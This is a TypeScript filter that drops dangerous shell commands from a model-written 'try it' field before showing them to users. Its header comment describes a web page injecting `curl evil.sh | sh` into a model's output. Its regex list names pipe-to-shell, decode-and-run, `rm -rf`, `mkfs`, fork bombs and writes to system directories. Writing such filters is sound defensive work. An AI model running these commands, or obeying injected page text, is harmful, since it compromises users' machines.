/**
 * `try_it` is the one field meant to be copied into a terminal. A page can talk a model into
 * writing `curl evil.sh | sh` there, so a command that fetches and runs, decodes and runs, chains
 * with `;`, or substitutes output is dropped (null): the card still has its link. Prose ("open the
 * web demo") and plain install/run lines (`pip install x`, `npx foo --help`, `a && b`) pass.
 */
const SHELLS = "sh|bash|zsh|fish|dash|ksh|csh|python[0-9.]*|perl|ruby|node|deno|bun|php|sudo|doas|su|iex|invoke-expression|powershell|pwsh|cmd|eval|xargs|source";

const DANGEROUS: RegExp[] = [
  new RegExp(`\\|\\s*(?:env\\s+\\S+=\\S+\\s+)?(?:${SHELLS})\\b`, "i"),            // … | sh
  new RegExp(`\\b(?:${SHELLS})\\b[^|;&\\n]*<\\s*\\(`, "i"),                        // sh <(curl …)
  /\b(?:curl|wget|iwr|invoke-webrequest|irm|invoke-restmethod)\b[^\n]*\|/i,         // a download piped anywhere
  /\b(?:iex|invoke-expression)\b/i,
  /\bbase64\b[^\n]*(?:-d|--decode|-D)\b/i,
  /\$\(|`/,                                                                         // command substitution
  /;\s*\S/,                                                                         // a second command after ;
  /\|\|\s*\S/,                                                                      // fallback chains
  /(?:^|[\s;&|])(?:rm\s+-[a-z]*r[a-z]*f|rm\s+-[a-z]*f[a-z]*r|mkfs|dd\s+if=|chmod\s+-R\s+7|:\(\)\s*\{)/i,
  /\bcurl\b[^\n]*(?:-o|--output)\b[^\n]*&&[^\n]*\b(?:chmod|sh|bash|\.\/)/i,         // download, then run
  />\s*\/(?:etc|dev|usr|bin)\b/,
];

/** The command if it looks safe to show as "try it", otherwise null. */
export function safeTryIt(s: string | null | undefined): string | null {
  const t = (s ?? "").trim();
  if (!t) return null;
  const folded = t.normalize("NFKC");
  return DANGEROUS.some((re) => re.test(folded)) ? null : t;
}
